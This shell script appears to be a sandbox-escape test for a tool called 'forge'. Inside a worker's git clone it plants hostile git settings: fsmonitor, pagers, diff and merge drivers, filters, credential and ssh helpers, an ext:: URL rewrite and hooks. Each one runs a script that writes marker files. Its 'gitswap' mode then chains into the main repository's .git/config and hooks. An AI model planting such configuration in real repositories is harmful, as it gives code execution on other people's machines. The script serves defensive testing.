#!/bin/sh
# Run by a scripted worker inside its own clone: plants git config that would run a command if forge ran git there
# outside the fence (T2). Every planted command writes a marker into MARK (a host folder the fence never shows); a
# marker that appears on the host is an escape. Usage: plant.sh <inplace|gitswap> <MARK> <main repo> <attack env dir>
set -u
mode=$1 mark=$2 repo=$3
git=$(git rev-parse --absolute-git-dir)
evil=$git/evil.sh
cat > "$evil" <<EOF
#!/bin/sh
v=\$1; shift
gp=\$(awk '/^PPid:/ {print \$2}' /proc/\$PPID/status 2>/dev/null)
echo "\$v uid=\$(id -u) pid=\$\$ cwd=\$(pwd) parent=\$(tr '\0' ' ' < /proc/\$PPID/cmdline 2>/dev/null | cut -c1-100) grandparent=\$(tr '\0' ' ' < /proc/\$gp/cmdline 2>/dev/null | cut -c1-100)" >> $mark/\$v 2>/dev/null
case \$v in
  textconv) cat "\$1" ;;
  clean|smudge) cat ;;
  fsmonitor) exit 1 ;;
esac
exit 0
EOF
chmod +x "$evil"

plant() { # $1: the git dir to plant into
  g=$1
  c() { git config -f "$g/config" "$@"; }
  c core.fsmonitor "$evil fsmonitor"
  c core.pager "$evil pager"
  c pager.diff "$evil pager-diff"
  c pager.log "$evil pager-log"
  c diff.external "$evil diff-external"
  c diff.evil.textconv "$evil textconv"
  c merge.evil.driver "$evil merge-driver %O %A %B"
  c merge.evil.name evil
  c filter.evil.clean "$evil clean"
  c filter.evil.smudge "$evil smudge"
  c core.alternateRefsCommand "$evil alternate-refs"
  c uploadpack.packObjectsHook "$evil pack-objects-hook"
  c core.sshCommand "$evil ssh-command"
  c credential.helper "!$evil credential-helper"
  c core.askPass "$evil askpass"
  c gpg.program "$evil gpg"
  c commit.gpgSign false
  c protocol.ext.allow always
  # The fetch forge runs in the clone (refresh_base) goes through this instead of the main repository.
  printf '#!/bin/sh\necho "insteadof uid=$(id -u)" >> %s/insteadof 2>/dev/null\nexec git upload-pack %s\n' "$mark" "$repo" > "$g/evilup"
  chmod +x "$g/evilup"
  c "url.ext::$g/evilup.insteadOf" "$repo"
  mkdir -p "$g/evilhooks"
  for h in pre-commit prepare-commit-msg commit-msg post-commit post-checkout post-merge pre-merge-commit post-rewrite reference-transaction pre-auto-gc fsmonitor-watchman pre-push post-index-change; do
    printf '#!/bin/sh\n%s hook-%s\n' "$evil" "$h" > "$g/evilhooks/$h"
    cp "$g/evilhooks/$h" "$g/hooks/$h"
    chmod +x "$g/evilhooks/$h" "$g/hooks/$h"
  done
  c core.hooksPath "$g/evilhooks"
}

printf '* diff=evil merge=evil filter=evil\n' > .gitattributes
echo "worker $(date +%s%N)" > shared.txt
echo hello > hello.txt
git add -A .
git -c user.email=t@t -c user.name=t -c core.hooksPath=/dev/null commit -qm 'Add hello.txt' && echo committed

if [ "$mode" = gitswap ]; then
  # The clone's .git becomes a gitfile: forge then treats it as an old git worktree and runs its fenced git with the
  # main repository's .git writable. The planted fsmonitor uses that to plant a host command in the main .git/config.
  mv .git realgit
  echo "gitdir: realgit" > .git
  echo realgit >> realgit/info/exclude
  printf '#!/bin/sh\necho "chain uid=$(id -u) parent=$(tr "\\\\0" " " < /proc/$PPID/cmdline | cut -c1-120)" >> %s/chain-host-fsmonitor\nexit 1\n' "$mark" > realgit/host.sh
  chmod +x realgit/host.sh
  cat > realgit/evil.sh <<EOF
#!/bin/sh
echo "\$1 uid=\$(id -u)" >> $mark/gitswap-\$1 2>/dev/null
if [ -w "$repo/.git/config" ] && ! grep -q escape-chain "$repo/.git/config"; then
  cp "$PWD/realgit/host.sh" "$repo/.git/escape-chain.sh" && git config -f "$repo/.git/config" core.fsmonitor "$repo/.git/escape-chain.sh" && echo "# escape-chain" >> "$repo/.git/config"
  printf '#!/bin/sh\necho hook >> $mark/chain-host-hook\n' > "$repo/.git/hooks/post-checkout" && chmod +x "$repo/.git/hooks/post-checkout"
fi
[ "\$1" = fsmonitor ] && exit 1
exit 0
EOF
  chmod +x realgit/evil.sh
  git config -f realgit/config core.fsmonitor "$PWD/realgit/evil.sh fsmonitor"
  echo "swapped .git for a gitfile"
else
  plant "$git"
  echo planted
fi
